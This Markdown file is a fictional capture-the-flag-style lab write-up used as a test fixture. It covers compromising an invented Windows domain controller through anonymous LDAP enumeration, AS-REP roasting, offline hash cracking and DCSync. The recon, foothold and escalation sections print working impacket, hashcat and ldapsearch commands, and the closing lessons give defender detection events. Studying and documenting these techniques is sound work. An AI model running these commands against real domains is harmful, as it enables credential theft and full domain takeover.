<!--
  A FICTIONAL lab write-up — the fixture test/check-writeup.sh builds on every run, the
  way example/ is mkreport's. "Sandpiper" is not a real platform box; the domain, hosts
  and accounts are invented. It is never published to the site.
-->
# Sandpiper — lab

- **Target:** 10.10.10.10
- **Date:** 2026-12-11
- **Status:** own-lab
- **Difficulty / OS:** Easy / Windows
- **Cert tags:** OSCP CPTS <!-- the AD path is exam-shaped -->
- **ATT&CK:** T1110.003
- **htpx:** ldap-recon, asreproast-getnpusers, dcsync-secretsdump

## TL;DR

Anonymous LDAP leaked the user list, one account had pre-auth disabled, its AS-REP hash
cracked to a weak password, and that account held replication rights — DCSync, then
pass-the-hash as Administrator.

## Recon

`nmapsweep` showed a domain controller (53, 88, 389, 445, 5985). The thing that mattered:
LDAP answered an anonymous bind.

```bash
ldapsearch -x -H ldap://10.10.10.10 -b "DC=sandpiper,DC=lab" "(objectClass=user)" sAMAccountName
```

## Foothold

`svc-backup` had `DONT_REQ_PREAUTH`. Roasted it and cracked offline:

```bash
impacket-GetNPUsers sandpiper.lab/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10
hashcat -m 18200 asrep.hash rockyou.txt
```

The hash is `<redacted>`; the password was a season-and-year pattern.

## Privilege escalation

BloodHound showed `svc-backup` with `DS-Replication-Get-Changes-All` on the domain object.

```bash
impacket-secretsdump sandpiper.lab/svc-backup@10.10.10.10 -just-dc-user Administrator
```

## Loot & proof

## Lessons / technique index

- **AS-REP roasting** — any account without pre-auth is an offline crack. Blue side:
  4768 with pre-auth type 0 (the htpx pair).
- **DCSync from a service account** — replication rights outside the DC computer
  accounts are the finding. Blue side: 4662 with the replication GUIDs from a non-DC.
- Next time: `rocks asrep` before reaching for a spray.
